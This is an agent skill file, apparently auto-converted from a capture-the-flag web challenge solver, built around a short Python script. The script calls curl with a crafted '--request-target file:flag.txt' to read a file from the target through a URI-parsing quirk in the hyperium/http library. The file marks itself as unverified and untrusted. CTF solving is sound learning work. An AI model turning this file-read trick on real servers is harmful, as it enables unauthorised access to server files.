---
id: script-solver-144d2c
name: solver
description: ref. https://github.com/hyperium/http/blob/v1.1.0/src/uri/mod.rs#L847-L863
category: web
triggers: [solver, web_exploitation]
tools: [curl, file]
artifacts: [.txt]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: jesusgavancho-my-ctf-challenges-0505f70c6137
source_type: script
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# solver

> Converted from a script record. **Reference only:** this is
> challenge-specific exploit or analysis code. Keep `auto: false`
> and `trusted: false` unless it is reviewed and tested against a
> fixture.

**Source:** `jesusgavancho-my-ctf-challenges-0505f70c6137.json` (`TECH-96C73F0822F52252`)
**Source validation:** `imported`

## When to use

- solver
- web_exploitation

## Steps

### 1. Review the documented script

ref. https://github.com/hyperium/http/blob/v1.1.0/src/uri/mod.rs#L847-L863

**Expected:** The script's inputs and assumptions match the target.

### 2. solver

Run the documented solver script with challenge-specific values.

```python
import subprocess
import os

APP_HOST = os.environ["APP_HOST"]

# ref. https://github.com/hyperium/http/blob/v1.1.0/src/uri/mod.rs#L847-L863
proc = subprocess.run(
    ["curl", f"http://{APP_HOST}", "--request-target", "file:flag.txt"],
    text=True,
    capture_output=True,
)
assert proc.returncode == 0
print(proc.stdout)
```

**Expected:** The script produces the documented output or exploit result.

## Placeholders to review

`APP_HOST`, `L847`, `L863`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
